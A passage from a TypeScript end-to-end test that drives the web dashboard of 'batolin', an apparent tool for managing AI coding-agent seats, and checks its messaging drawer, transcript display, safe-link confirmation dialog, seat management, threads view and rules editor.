        `Send to @ui, @${fanoutAndPasteCheck.fanoutChipSeat}`,
        "Send button must name all recipients (0059 §4)",
      );
      await cdp.click("#drawer-compose-send");
      await cdp.waitFor(
        'document.getElementById("drawer-fanout-bar").hidden && document.getElementById("drawer-attach-tray").hidden',
      );
      await cdp.waitFor(
        '(document.getElementById("drawer-sent-list")?.textContent ?? "").includes("Also addressed to") && (document.getElementById("drawer-sent-list")?.textContent ?? "").includes("checklist.md")',
      );

      // Open @copy (marked in demo rules.show.cannot_answer) and verify pre-send warning
      await cdp.click("#drawer-close");
      await cdp.waitFor('document.getElementById("seat-drawer").hidden');
      await cdp.clickReal('#territory-graph [data-seat="copy"]');
      await cdp.waitFor(
        '!document.getElementById("seat-drawer").hidden && (document.getElementById("drawer-seat-name")?.textContent ?? "").includes("copy")',
      );
      await cdp.waitFor('!document.getElementById("drawer-compose-warn").hidden');
      const warnText = await cdp.eval<string>(
        'document.getElementById("drawer-compose-warn")?.textContent ?? ""',
      );
      assert.ok(warnText.includes("cannot reply to you"), `unexpected warning: ${warnText}`);

      // Clicking @api's in-place card on the board opens the seat drawer directly.
      await cdp.click("#drawer-close");
      await cdp.waitFor('document.getElementById("seat-drawer").hidden');
      await cdp.clickReal('#territory-graph [data-seat="api"]');
      await cdp.waitFor(
        '!document.getElementById("seat-drawer").hidden && (document.getElementById("drawer-seat-name")?.textContent ?? "").includes("api")',
      );
      await cdp.eval(`(() => {
        const inp = document.getElementById("drawer-compose-input");
        inp.value = "Check remote rejection";
        inp.dispatchEvent(new Event("input", { bubbles: true }));
      })()`);
      await cdp.click("#drawer-compose-send");
      await cdp.waitFor(
        'Array.from(document.querySelectorAll("#drawer-sent-list .drawer-sent-row.is-rejected")).some((r) => (r.textContent ?? "").includes("Check remote rejection"))',
      );
      const rejRows = await cdp.eval<string[]>(
        'Array.from(document.querySelectorAll("#drawer-sent-list .drawer-sent-row.is-rejected")).map((r) => r.textContent ?? "")',
      );
      const plainRej = rejRows.find((t) => t.includes("Check remote rejection")) ?? "";
      assert.ok(
        plainRej.includes('The batolin on "alice-desktop" does not accept messages'),
        `expected device-named rejection row, got: ${plainRej}`,
      );
      const partsRej = rejRows.find((t) => t.includes("checklist.md")) ?? "";
      if (partsRej !== "") {
        assert.ok(
          partsRej.includes('The batolin on "alice-desktop" is too old for quotes and files'),
          `expected parts-specific unsupported_target upgrade guidance, got: ${partsRej}`,
        );
      }

      // Re-open @ui from its in-place card on the board for transcript assertions below
      await cdp.click("#drawer-close");
      await cdp.waitFor('document.getElementById("seat-drawer").hidden');
      await cdp.clickReal('#territory-graph [data-seat="ui"]');
      await cdp.waitFor(
        '!document.getElementById("seat-drawer").hidden && (document.getElementById("drawer-seat-name")?.textContent ?? "").includes("ui")',
      );
      await cdp.click("#drawer-tab-transcript");
      await cdp.waitFor('!document.getElementById("drawer-transcript-pane").hidden');
      await cdp.waitFor(
        'document.querySelectorAll("#drawer-tx-list details.tx-fold").length === 2',
      );
      // @ui is currently `working`: batolin prompt separated from user, unknown gap inline outside fold, live tail fold
      const workingTx = await cdp.eval<{
        activeFilter: string;
        resultHidden: boolean;
        paneOverflowY: string;
        listOverflowY: string;
        turnCount: number;
        batolinRole: string;
        batolinIsUser: boolean;
        inlineGapCount: number;
        foldedGapCount: number;
        isLiveTailFold: boolean;
        hasLiveDot: boolean;
        tailFoldLabel: string;
        foldInitiallyOpen: boolean;
        hasFinalReply: boolean;
        finalReplyText: string;
        hasFinalCopyBtn: boolean;
      }>(`(() => {
        const pane = document.getElementById("drawer-transcript-pane");
        const list = document.getElementById("drawer-tx-list");
        const activeBtn = document.querySelector("#drawer-tx-filters .tx-filter.is-on");
        const folds = Array.from(list.querySelectorAll("details.tx-fold"));
        const tailFold = folds[folds.length - 1];
        const batolinRow = list.querySelector(".tx-row.tx-batolin");
        const finalRow = list.querySelector(".tx-row.is-agent.is-final");
        return {
          activeFilter: activeBtn?.getAttribute("data-tx-filter") ?? "",
          resultHidden: Boolean(document.getElementById("drawer-result-sec")?.hidden),
          paneOverflowY: getComputedStyle(pane).overflowY,
          listOverflowY: getComputedStyle(list).overflowY,
          turnCount: list.querySelectorAll("li.tx-turn").length,
          batolinRole: batolinRow?.querySelector(".tx-role")?.textContent ?? "",
          batolinIsUser: Boolean(batolinRow?.classList.contains("is-user")),
          inlineGapCount: list.querySelectorAll("li.tx-turn > .tx-row.tx-unknown").length,
          foldedGapCount: list.querySelectorAll("details.tx-fold .tx-row.tx-unknown").length,
          isLiveTailFold: Boolean(tailFold?.classList.contains("is-live")),
          hasLiveDot: list.querySelector(".tx-live-dot") !== null,
          tailFoldLabel: tailFold?.querySelector(".tx-fold-lbl")?.textContent ?? "",
          foldInitiallyOpen: Boolean(tailFold?.open),
          hasFinalReply: finalRow !== null,
          finalReplyText: finalRow?.querySelector(".tx-body")?.textContent ?? "",
          hasFinalCopyBtn: finalRow?.querySelector(".tx-copy-btn") !== null,
        };
      })()`);
      assert.equal(workingTx.activeFilter, "chat", "default transcript filter must be chat");
      assert.equal(workingTx.resultHidden, true, "duplicate result card must stay hidden");
      assert.equal(workingTx.paneOverflowY, "hidden", "right pane must keep toolbar pinned");
      assert.equal(workingTx.listOverflowY, "auto", "tx-list must own vertical scrolling");
      assert.equal(workingTx.turnCount, 1);
      assert.equal(workingTx.batolinRole, "Message via batolin");
      assert.equal(workingTx.batolinIsUser, false, "batolin delivery must not carry is-user");
      assert.equal(workingTx.inlineGapCount, 1, "unknown gap must render inline in Chat");
      assert.equal(workingTx.foldedGapCount, 0, "unknown gap must never be hidden inside a fold");
      assert.equal(workingTx.isLiveTailFold, true, "working seat shows live progress fold");
      assert.equal(workingTx.hasLiveDot, true, "working fold renders live indicator dot");
      assert.ok(
        workingTx.tailFoldLabel.includes("Working") &&
          workingTx.tailFoldLabel.includes("1 message") &&
          workingTx.tailFoldLabel.includes("1 tool call"),
        `fold label must keep prior steps under Working while surfacing the latest reply: ${workingTx.tailFoldLabel}`,
      );
      assert.equal(
        workingTx.foldInitiallyOpen,
        false,
        "intermediate steps stay folded until clicked",
      );
      assert.equal(
        workingTx.hasFinalReply,
        true,
        "working seat must surface its trailing assistant reply visibly below the Working fold",
      );
      assert.ok(
        workingTx.finalReplyText.includes("已替换 structuredClone transfer 选项"),
        `visible working reply must show the latest assistant message: ${workingTx.finalReplyText}`,
      );
      assert.equal(
        workingTx.hasFinalCopyBtn,
        true,
        "visible latest reply on a working seat exposes copy button",
      );

      // Expanding the progress fold reveals nested tool/progress rows; switching filters keeps unknown gaps visible
      await cdp.click("#drawer-tx-list details.tx-fold summary");
      await cdp.waitFor('Boolean(document.querySelector("#drawer-tx-list details.tx-fold")?.open)');
      await cdp.click('#drawer-tx-filters button[data-tx-filter="tools"]');
      await cdp.waitFor(
        'document.querySelectorAll("#drawer-tx-list li.tx-turn.is-flat").length >= 4',
      );
      assert.equal(
        await cdp.eval<number>(
          'document.querySelectorAll("#drawer-tx-list .tx-row.tx-unknown").length',
        ),
        1,
        "Tools filter must keep unknown gap markers visible",
      );
      await cdp.click('#drawer-tx-filters button[data-tx-filter="chat"]');
      await cdp.waitFor(
        'document.querySelectorAll("#drawer-tx-list details.tx-fold").length === 2',
      );
      assert.equal(
        await cdp.eval<boolean>(
          'Boolean(document.querySelector("#drawer-tx-list details.tx-fold")?.open)',
        ),
        true,
        "expanded fold must stay open across filter re-renders",
      );

      await cdp.click("#drawer-close");
      await cdp.waitFor('document.getElementById("seat-drawer").hidden');

      // Open completed @copy seat drawer: verifies promoted substantive mid-turn reply before brief 'Done.' + copy button
      await cdp.clickReal('#territory-graph [data-seat="copy"]');
      await cdp.waitFor('!document.getElementById("seat-drawer").hidden');
      await cdp.click("#drawer-tab-transcript");
      await cdp.waitFor(
        'document.querySelector("#drawer-tx-list .tx-row.is-agent.is-final .tx-copy-btn") !== null',
      );
      const idleTx = await cdp.eval<{
        isLiveFold: boolean;
        firstFoldLabel: string;
        promotedText: string;
        finalText: string;
        hasCopyBtn: boolean;
      }>(`(() => {
        const list = document.getElementById("drawer-tx-list");
        const fold = list.querySelector("details.tx-fold");
        return {
          isLiveFold: Boolean(fold?.classList.contains("is-live")),
          firstFoldLabel: fold?.querySelector(".tx-fold-lbl")?.textContent ?? "",
          promotedText: list.querySelector(".tx-row.is-agent.is-promoted .tx-body")?.textContent ?? "",
          finalText: list.querySelector(".tx-row.is-agent.is-final .tx-body")?.textContent ?? "",
          hasCopyBtn: list.querySelector(".tx-row.is-agent.is-final .tx-copy-btn") !== null,
        };
      })()`);
      assert.equal(idleTx.isLiveFold, false, "completed seat fold must not be marked live");
      assert.equal(idleTx.firstFoldLabel, "1 message · 1 tool call");
      assert.ok(
        idleTx.promotedText.includes("Drafted two headline candidates"),
        `substantive earlier reply must stay visible before brief closing: ${idleTx.promotedText}`,
      );
      assert.equal(idleTx.finalText, "Done.");
      assert.equal(idleTx.hasCopyBtn, true, "completed final reply exposes hover copy button");
      await cdp.click("#drawer-close");
      await cdp.waitFor('document.getElementById("seat-drawer").hidden');

      // Open @api seat drawer via its in-place card on the board and verify #562 safe link guardrails + confirmation dialog
      await cdp.clickReal('#territory-graph [data-seat="api"]');
      await cdp.waitFor('!document.getElementById("seat-drawer").hidden');
      const linkChips = await cdp.eval<{
        anchorCount: number;
        hosts: string[];
        hostClipped: boolean[];
      }>(`(() => {
        const sec = document.getElementById("drawer-health-sec");
        const btns = Array.from(sec.querySelectorAll("button.safe-link-btn"));
        return {
          anchorCount: sec.querySelectorAll("a").length,
          hosts: btns.map((b) => b.querySelector(".safe-link-host")?.textContent ?? ""),
          hostClipped: btns.map((b) => {
            const h = b.querySelector(".safe-link-host");
            return h ? h.scrollWidth > h.clientWidth + 1 : true;
          }),
        };
      })()`);
      assert.equal(linkChips.anchorCount, 0, "drawer must not render direct <a> links");
      assert.deepEqual(
        linkChips.hosts,
        ["github.com", "xn--mnchen-3ya.de"],
        "only safe public HTTPS URLs render, with punycode hostname always visible",
      );
      assert.deepEqual(
        linkChips.hostClipped,
        [false, false],
        "visible hostnames must never be clipped or ellipsized",
      );

      // Clicking a link opens in-page confirmation without navigating or fetching the URL
      const beforeHref = await cdp.eval<string>("location.href");
      const confirmInfo = await cdp.eval<{
        sheetHidden: boolean;
        afterHref: string;
        fullUrl: string;
        fromSeat: string;
        noteText: string;
        openHref: string;
        openTarget: string;
        openRel: string;
        initiallyDisabled: string | null;
        hiddenAfterEarlyClick: boolean;
      }>(`(() => {
        const trigger = document.querySelector('#drawer-health-sec button.safe-link-btn[data-safe-link-host="xn--mnchen-3ya.de"]');
        if (trigger instanceof HTMLElement) trigger.click();
        const s = document.getElementById("link-confirm-sheet");
        const a = s.querySelector('[data-link-open="1"]');
        const initiallyDisabled = a?.getAttribute("aria-disabled") ?? null;
        if (a instanceof HTMLElement) a.click();
        return {
          sheetHidden: s.hidden,
          afterHref: location.href,
          fullUrl: s.querySelector(".link-confirm-url")?.textContent ?? "",
          fromSeat: s.querySelector(".link-confirm-meta dd")?.textContent ?? "",
          noteText: s.querySelector(".link-confirm-note")?.textContent ?? "",
          openHref: a?.getAttribute("href") ?? "",
          openTarget: a?.getAttribute("target") ?? "",
          openRel: a?.getAttribute("rel") ?? "",
          initiallyDisabled,
          hiddenAfterEarlyClick: s.hidden,
        };
      })()`);
      assert.equal(confirmInfo.sheetHidden, false);
      assert.equal(
        confirmInfo.afterHref,
        beforeHref,
        "clicking a session link must not navigate directly",
      );
      assert.equal(confirmInfo.fullUrl, "https://xn--mnchen-3ya.de/docs");
      assert.equal(confirmInfo.fromSeat, "@api · my-fleet", "From seat leads with @seat · line");
      assert.ok(
        confirmInfo.noteText.includes("carry what the session has read"),
        "note warns about URL exfiltration risk",
      );
      assert.equal(confirmInfo.openHref, "https://xn--mnchen-3ya.de/docs");
      assert.equal(confirmInfo.openTarget, "_blank");
      assert.equal(confirmInfo.openRel, "noopener noreferrer");
      assert.equal(
        confirmInfo.initiallyDisabled,
        "true",
        "Open in new tab must be guarded against double-click for the first 400ms",
      );
      // Immediate second click on Open during 400ms arming window must not close or navigate
      assert.equal(
        confirmInfo.hiddenAfterEarlyClick,
        false,
        "early click on Open in new tab must be ignored during arming window",
      );
      await cdp.waitFor(
        'document.querySelector(\'#link-confirm-sheet [data-link-open="1"]\')?.getAttribute("aria-disabled") === null',
      );

      await cdp.click('#link-confirm-sheet [data-link-copy="1"]');
      await cdp.waitFor(
        '!document.getElementById("now-receipt").hidden && (document.getElementById("now-receipt").textContent ?? "").includes("Copied link address")',
      );
      // Escape closes the link confirmation dialog while keeping the seat drawer open
      await cdp.eval(
        `window.dispatchEvent(new KeyboardEvent("keydown", { key: "Escape", bubbles: true }))`,
      );
      await cdp.waitFor('document.getElementById("link-confirm-sheet").hidden');
      assert.equal(
        await cdp.eval<boolean>('document.getElementById("seat-drawer").hidden'),
        false,
        "Escape should close external link confirmation before closing the seat drawer",
      );
      await cdp.click("#drawer-close");
      await cdp.waitFor('document.getElementById("seat-drawer").hidden');
      await assertNoVisibleHidden("link-confirm-closed");

      // 0051 Declare & remove a seat from the page (#637)
      await cdp.click("#new-seat-btn");
      await cdp.waitFor(
        '!document.getElementById("seat-form-sheet").hidden && document.getElementById("sf-name") !== null',
      );
      const warnVisible = await cdp.eval<boolean>(
        'document.getElementById("seat-form-sheet").textContent.includes("has not pre-allowed batolin commands")',
      );
      assert.equal(warnVisible, true, "must warn when Claude Code account lacks batolin allowlist");
      await cdp.eval(`(() => {
        const nameInp = document.getElementById("sf-name");
        nameInp.value = "e2e-qa";
        nameInp.dispatchEvent(new Event("input", { bubbles: true }));
        const cwdInp = document.getElementById("sf-cwd");
        cwdInp.value = "/srv/batolin";
        cwdInp.dispatchEvent(new Event("input", { bubbles: true }));
      })()`);
      await cdp.click("#sf-preview-btn");
      await cdp.waitFor('document.getElementById("sf-confirm-add-btn") !== null');
      const confirmAddText = await cdp.eval<string>(
        'document.getElementById("seat-form-sheet")?.textContent ?? ""',
      );
      assert.ok(
        confirmAddText.includes('"my-fleet:e2e-qa"'),
        "must quote seat name on its own line",
      );
      assert.ok(
        confirmAddText.includes('"permission_mode": "manual"'),
        "must show exact declaration",
      );
      await cdp.click("#sf-confirm-add-btn");
      await cdp.waitFor('document.getElementById("seat-form-sheet").hidden');
      await cdp.waitFor(
        '(document.getElementById("now-receipt")?.textContent ?? "").includes("Added my-fleet:e2e-qa. It starts when a message arrives.")',
      );
      // Newly created seat drawer opens automatically in stopped state with matching account & no fake context
      await cdp.waitFor(
        '!document.getElementById("seat-drawer").hidden && (document.getElementById("drawer-seat-name")?.textContent ?? "").includes("e2e-qa")',
      );
      const drawerText = await cdp.eval<string>(
        'document.getElementById("seat-drawer")?.textContent ?? ""',
      );
      assert.equal(
        drawerText.includes("36%"),
        false,
        "newly added seat must not show fake context",
      );
      await cdp.click("#drawer-remove-seat-btn");
      await cdp.waitFor('document.getElementById("sf-confirm-remove-btn") !== null');
      const confirmRmText = await cdp.eval<string>(
        'document.getElementById("seat-form-sheet")?.textContent ?? ""',
      );
      assert.ok(confirmRmText.includes('"my-fleet:e2e-qa"'), "removal quotes declared seat");
      assert.equal(
        confirmRmText.includes("undelivered message"),
        false,
        "empty queue must not claim dropped messages",
      );
      await cdp.click("#sf-confirm-remove-btn");
      await cdp.waitFor(
        'document.getElementById("seat-form-sheet").hidden && document.getElementById("seat-drawer").hidden',
      );

      // Cross-user boundary: foreign seat on team-line renders zero clickable links (plain text only)
      await cdp.eval(`(() => {
        const sel = document.getElementById("line-select");
        sel.value = "team-line";
        sel.dispatchEvent(new Event("change", { bubbles: true }));
      })()`);
      await cdp.waitFor(
        "document.querySelector('#territory-graph [data-seat=\"sam-core\"]') !== null",
      );
      await cdp.clickReal('#territory-graph [data-seat="sam-core"]');
      await cdp.waitFor('!document.getElementById("seat-drawer").hidden');
      const foreignLinkCheck = await cdp.eval<{
        linkBtns: number;
        anchors: number;
        detailText: string;
      }>(`({
        linkBtns: document.querySelectorAll("#drawer-health-sec .safe-link-btn").length,
        anchors: document.querySelectorAll("#drawer-health-sec a").length,
        detailText: document.getElementById("drawer-detail")?.textContent ?? "",
      })`);
      assert.equal(
        foreignLinkCheck.linkBtns,
        0,
        "foreign user seats must not render clickable links",
      );
      assert.equal(
        foreignLinkCheck.anchors,
        0,
        "foreign user seats must not render direct <a> links",
      );
      assert.ok(
        foreignLinkCheck.detailText.includes("https://github.com/example/batolin/pull/999"),
        "foreign seat waiting_for URL must still be visible as plain text",
      );
      const samSub = await cdp.eval<string>(
        'document.getElementById("drawer-seat-sub")?.textContent ?? ""',
      );
      assert.equal(
        samSub,
        "team-line · claude-code · another computer",
        `foreign seat sam-core must show another computer, got: ${samSub}`,
      );
      await cdp.click("#drawer-close");
      await cdp.waitFor('document.getElementById("seat-drawer").hidden');

      // Foreign seat mia-qa on team-line carries remote_reason: null so it renders `another computer` (not `alice-laptop`, #1119)
      await cdp.clickReal('#territory-graph [data-seat="mia-qa"]');
      await cdp.waitFor('!document.getElementById("seat-drawer").hidden');
      const miaCheck = await cdp.eval<{ sub: string; actionButtons: string[] }>(`({
        sub: document.getElementById("drawer-seat-sub")?.textContent ?? "",
        actionButtons: Array.from(document.querySelectorAll("#drawer-actions button")).map((b) => (b.textContent ?? "").trim()),
      })`);
      assert.equal(
        miaCheck.sub,
        "team-line · codex · another computer",
        `foreign seat mia-qa must show another computer instead of local device, got: ${miaCheck.sub}`,
      );
      assert.equal(
        miaCheck.actionButtons.some((t) => /^(Start|Stop|Clear|Change session|Remove)$/.test(t)),
        false,
        `foreign seat mia-qa must not offer local lifecycle controls: ${JSON.stringify(miaCheck.actionButtons)}`,
      );
      await cdp.screenshot("issue-1119-team-line-mia-qa-another-computer");
      await cdp.click("#drawer-close");
      await cdp.waitFor('document.getElementById("seat-drawer").hidden');
      // Shared line blueprint hint must include `batolin rules push team-line`
      await cdp.click("#lens-perm-btn");
      await cdp.waitFor(
        'document.documentElement.dataset.canvasLens === "perm" && document.querySelector("#territory-graph .t-perm-badge") !== null',
      );
      await cdp.click("#territory-graph .t-perm-badge");
      await cdp.waitFor(
        '!document.getElementById("now-receipt").hidden && (document.getElementById("now-receipt").textContent ?? "").includes("batolin rules push team-line")',
      );
      await cdp.click("#lens-perm-btn");
      await cdp.waitFor('document.documentElement.dataset.canvasLens === "flow"');
      await cdp.eval(`(() => {
        const sel = document.getElementById("line-select");
        sel.value = "my-fleet";
        sel.dispatchEvent(new Event("change", { bubbles: true }));
      })()`);
      await cdp.waitFor('document.querySelectorAll("#territory-graph [data-seat]").length >= 5');

      // Top nav shows only Board and Ops; open Board-docked Threads drawer and verify real content + zero [hidden] leaks
      assert.deepEqual(
        await cdp.eval<string[]>(
          'Array.from(document.querySelectorAll("nav.views button[data-view]")).map((b) => b.getAttribute("data-view") ?? "")',
        ),
        ["now", "dev"],
      );
      assert.equal(await cdp.eval<boolean>('document.getElementById("roster") === null'), true);
      await cdp.click("#board-threads-btn");
      await cdp.waitFor('!document.getElementById("board-threads-drawer").hidden');
      await cdp.waitFor('document.querySelectorAll("#tasks .task-item").length >= 1');
      await cdp.waitFor(
        'document.querySelectorAll("#territory-graph [data-seat].is-hi").length >= 1',
      );
      const threadBodyLen = await cdp.eval<number>(
        '(document.getElementById("thread-body")?.textContent ?? "").trim().length',
      );
      assert.ok(threadBodyLen > 0, "Threads view must render message body content");
      // Select a 2-message non-scrolling thread (`改落地页`) -> jump rail stays hidden, while
      // waiting message carries a light warm ground; when `#thread-body` overflows, rail appears
      // with a single roving Tab stop.
      const twoMessages = `Array.from(document.querySelectorAll("#tasks button.task")).find(
        (b) => (b.textContent ?? "").includes("落地页") || (b.textContent ?? "").includes("0.2.0"),
      )`;
      await cdp.waitFor(`${twoMessages} !== undefined`);
      await cdp.eval(`${twoMessages}.click()`);
      await cdp.waitFor('document.querySelectorAll("#thread-body li.msg").length >= 2');
      // The rail is there for a frame when the thread is drawn (#1138), then hidden.
      await cdp.waitFor(`(() => {
        const body = document.getElementById("thread-body");
        const fits = body.scrollHeight <= body.clientHeight + 4;
        return fits && document.getElementById("thread-jump-rail").hidden;
      })()`);
      const draftingCheck = await cdp.eval<{
        bubbleShadow: string;
        asksBg: string;
        pillShadow: string;
        scrollVisible: boolean;
        railDots: number;
        tabStops: number;
      }>(`(async () => {
        const body = document.getElementById("thread-body");
        const rail = document.getElementById("thread-jump-rail");
        const b = document.querySelector("#thread-body .bubble");
        const asksB = document.querySelector("#thread-body li.msg.asks .bubble");
        const p = document.querySelector("#tasks-status-pills .tasks-st-pill.is-on");
        const prevMaxH = body.style.maxHeight;
        const prevFlex = body.style.flex;
        body.style.maxHeight = "96px";
        body.style.flex = "0 0 96px";
        body.dispatchEvent(new Event("scroll"));
        await new Promise((r) => requestAnimationFrame(() => requestAnimationFrame(r)));
        const scrollVisible = !rail.hidden;
        const dots = Array.from(document.querySelectorAll("#thread-jump-rail .tx-rail-dot"));
        const railDots = dots.length;
        const tabStops = dots.filter((d) => d.tabIndex === 0).length;
        body.style.maxHeight = prevMaxH;
        body.style.flex = prevFlex;
        body.dispatchEvent(new Event("scroll"));
        await new Promise((r) => requestAnimationFrame(() => requestAnimationFrame(r)));
        return {
          bubbleShadow: b ? getComputedStyle(b).boxShadow : "",
          asksBg: asksB ? getComputedStyle(asksB).backgroundColor : "",
          pillShadow: p ? getComputedStyle(p).boxShadow : "",
          scrollVisible,
          railDots,
          tabStops,
        };
      })()`);
      assert.equal(
        draftingCheck.bubbleShadow,
        "none",
        "thread messages use borderless drafting rows",
      );
      assert.notEqual(
        draftingCheck.asksBg,
        "rgba(0, 0, 0, 0)",
        "message waiting on the person keeps a light ground",
      );
      assert.equal(draftingCheck.pillShadow, "none", "thread status tabs use flush hairline tabs");
      assert.equal(
        draftingCheck.scrollVisible,
        true,
        "jump rail mounts when thread body overflows vertically",
      );
      assert.ok(draftingCheck.railDots >= 2, "overflowing thread mounts dotted jump rail pips");
      assert.equal(draftingCheck.tabStops, 1, "jump rail exposes a single Tab stop");

      // Issue #753: across the first five threads on my-fleet, #composer-to-label and the
      // "Open @<seat> details" button always name the same seat (or "—" when no seat applies).
      const boxMatches = await cdp.eval<Array<{ label: string; btn: string }>>(`(() => {
        const rows = Array.from(document.querySelectorAll("#tasks button.task")).slice(0, 5);
        const out = [];
        for (const row of rows) {
          row.click();
          const label = (document.getElementById("composer-to-label")?.textContent ?? "").trim();
          const btn = (document.querySelector("#composer-note button")?.textContent ?? "").trim();
          out.push({ label, btn });
        }
        return out;
      })()`);
      assert.ok(boxMatches.length >= 3, "expected multiple threads on my-fleet");
      for (const item of boxMatches) {
        if (item.btn !== "") {
          assert.equal(
            item.btn,
            `Open ${item.label} details`,
            `#composer-to-label (${item.label}) must match button (${item.btn})`,
          );
        } else {
          assert.equal(item.label, "—");
        }
      }
      await assertNoVisibleHidden("threads");

      // Narrow viewports on Threads: message timeline stays readable above composer; no horizontal overflow at 420px
      for (const vp of [
        { width: 900, height: 700 },
        { width: 420, height: 800 },
      ]) {
        await cdp.send("Emulation.setDeviceMetricsOverride", {
          width: vp.width,
          height: vp.height,
          deviceScaleFactor: 2,
          mobile: false,
        });
        await new Promise((r) => setTimeout(r, 120));
        const thLayout = await cdp.eval<{
          scrollW: number;
          innerW: number;
          bodyH: number;
          bodyBottom: number;
          composerTop: number;
        }>(`(() => {
          const tb = document.getElementById("thread-body").getBoundingClientRect();
          const cp = document.getElementById("composer").getBoundingClientRect();
          return {
            scrollW: document.documentElement.scrollWidth,
            innerW: window.innerWidth,
            bodyH: tb.height,
            bodyBottom: tb.bottom,
            composerTop: cp.top,
          };
        })()`);
        assert.ok(
          thLayout.bodyH >= 180,
          `Threads message body must stay >=180px tall at ${vp.width}x${vp.height}: ${JSON.stringify(thLayout)}`,
        );
        assert.ok(
          thLayout.bodyBottom <= thLayout.composerTop + 1,
          `Composer must not overlap thread body at ${vp.width}x${vp.height}: ${JSON.stringify(thLayout)}`,
        );
        assert.ok(
          thLayout.scrollW <= thLayout.innerW + 1,
          `Threads must not overflow horizontally at ${vp.width}x${vp.height}: ${JSON.stringify(thLayout)}`,
        );
      }
      await cdp.send("Emulation.setDeviceMetricsOverride", {
        width: 1360,
        height: 860,
        deviceScaleFactor: 2,
        mobile: false,
      });
      await cdp.click("#board-threads-close");
      await cdp.waitFor('document.getElementById("board-threads-drawer").hidden');

      // Open Operations view (rules / accounts / doctor) and verify [hidden] + log.query backfill
      await cdp.click('button[data-view="dev"]');
      await cdp.waitFor('!document.getElementById("view-dev").hidden');
      await cdp.waitFor(
        '(document.getElementById("accounts")?.textContent ?? "").includes("claude-code")',
      );
      await cdp.waitFor(
        '(document.getElementById("doctor")?.textContent ?? "").includes("local_ok")',
      );
      await cdp.waitFor(
        '(document.getElementById("log")?.textContent ?? "").includes("history-only-backfill")',
      );
      const lineOptions = await cdp.eval<{ value: string; text: string }[]>(`
        Array.from(document.getElementById("line-select").options).map((o) => ({
          value: o.value,
          text: o.textContent ?? "",
        }))
      `);
      const starterOpt = lineOptions.find((o) => o.value === "starter");
      const fleetOpt = lineOptions.find((o) => o.value === "my-fleet");
      assert.ok(
        starterOpt?.text.includes("(current)"),
        `starter must remain marked (current) despite historical line event: ${JSON.stringify(lineOptions)}`,
      );
      assert.equal(
        fleetOpt?.text.includes("(current)") ?? false,
        false,
        `my-fleet must not be marked (current) from backfilled log history: ${JSON.stringify(lineOptions)}`,
      );
      await assertNoVisibleHidden("ops");
      const rulesBtnDisp = await cdp.eval<{ edit: string; save: string; cancel: string }>(`({
        edit: getComputedStyle(document.getElementById("rules-edit-btn")).display,
        save: getComputedStyle(document.getElementById("rules-save-btn")).display,
        cancel: getComputedStyle(document.getElementById("rules-cancel-btn")).display,
      })`);
      assert.notEqual(rulesBtnDisp.edit, "none", "rules edit button must be visible");
      assert.equal(rulesBtnDisp.save, "none", "rules save button must be hidden when not editing");
      assert.equal(
        rulesBtnDisp.cancel,
        "none",
        "rules cancel button must be hidden when not editing",
      );

      // Save + same-tick line switch: widening and failing edits keep per-line draft and show receipts naming my-fleet
      await cdp.click("#rules-edit-btn");
      await cdp.waitFor('document.getElementById("rules-editor-input") !== null');
      const wideningDraft = await cdp.eval<string>(`(() => {
        const ta = document.getElementById("rules-editor-input");
        const parsed = JSON.parse(ta.value);
        parsed.limits = { ...(parsed.limits ?? {}), seat_hour: 87 };
        const next = JSON.stringify(parsed, null, 2);
        ta.value = next;
        ta.dispatchEvent(new Event("input", { bubbles: true }));
        document.getElementById("rules-save-btn").click();
        const sel = document.getElementById("line-select");
        sel.value = "starter";
        sel.dispatchEvent(new Event("change", { bubbles: true }));
        return next;
      })()`);
      await cdp.waitFor(
        'document.getElementById("line-select").value === "starter" && !document.getElementById("now-receipt").hidden && (document.getElementById("now-receipt").textContent ?? "").includes("my-fleet")',
      );
      // Switch back to my-fleet: unsaved widening text and widening confirmation box are restored
      await cdp.eval(`(() => {
        const sel = document.getElementById("line-select");
        sel.value = "my-fleet";
        sel.dispatchEvent(new Event("change", { bubbles: true }));
      })()`);
      await cdp.waitFor(
        'document.getElementById("rules-editor-input") !== null && document.querySelector("#rules .prop-widens") !== null',
      );
      const restoredWidening = await cdp.eval<string>(
        'document.getElementById("rules-editor-input").value',
      );
      assert.equal(
        restoredWidening,
        wideningDraft,
        "widening draft text must be restored after same-tick Save + line switch",
      );

      // Same-tick Save + switch for an edit that fails rules.check: receipt names my-fleet and draft is restored
      const failingDraft = await cdp.eval<string>(`(() => {
        const ta = document.getElementById("rules-editor-input");
        const parsed = JSON.parse(ta.value);
        parsed.limits = { ...(parsed.limits ?? {}), seat_hour: -1 };
        const next = JSON.stringify(parsed, null, 2);
        ta.value = next;
        ta.dispatchEvent(new Event("input", { bubbles: true }));
        document.getElementById("rules-save-btn").click();
        const sel = document.getElementById("line-select");
        sel.value = "starter";
        sel.dispatchEvent(new Event("change", { bubbles: true }));
        return next;
      })()`);
      await cdp.waitFor(
        'document.getElementById("line-select").value === "starter" && !document.getElementById("now-receipt").hidden && (document.getElementById("now-receipt").textContent ?? "").includes("Failed to save rules for my-fleet")',
      );
      await cdp.eval(`(() => {
        const sel = document.getElementById("line-select");
        sel.value = "my-fleet";
        sel.dispatchEvent(new Event("change", { bubbles: true }));
      })()`);
      await cdp.waitFor(
        'document.getElementById("rules-editor-input") !== null && !document.getElementById("rules-verdict").hidden',
      );
      const restoredFailing = await cdp.eval<string>(
        'document.getElementById("rules-editor-input").value',
      );
      assert.equal(
        restoredFailing,
        failingDraft,
        "failing rules draft text must be restored after same-tick Save + line switch",
      );
      // Cancel explicitly clears the retained draft
      await cdp.click("#rules-cancel-btn");
      await cdp.waitFor('document.getElementById("rules-editor-input") === null');

      // Verify 420px narrow viewport & 900px viewport: no horizontal overflow or topbar overlap on Ops
      for (const vp of [
        { width: 420, height: 840, checkOverlap: true },
        { width: 900, height: 800, checkOverlap: false },
      ]) {
        await cdp.send("Emulation.setDeviceMetricsOverride", {
          width: vp.width,
          height: vp.height,
          deviceScaleFactor: 2,
          mobile: false,
        });
        await new Promise((r) => setTimeout(r, 120));
        const layout = await cdp.eval<{ scrollW: number; innerW: number; overlaps: string[] }>(
          `(() => {
            const overlaps = [];
            if (${String(vp.checkOverlap)}) {
              const ids = [
                ["left", document.querySelector(".top-left-group")],
                ["views", document.querySelector(".views")],
                ["right", document.querySelector(".top-right")],
              ];
              for (let i = 0; i < ids.length; i++) {
                for (let j = i + 1; j < ids.length; j++) {
                  const a = ids[i][1].getBoundingClientRect();
                  const b = ids[j][1].getBoundingClientRect();
                  const ox = Math.min(a.right, b.right) - Math.max(a.left, b.left);
                  const oy = Math.min(a.bottom, b.bottom) - Math.max(a.top, b.top);
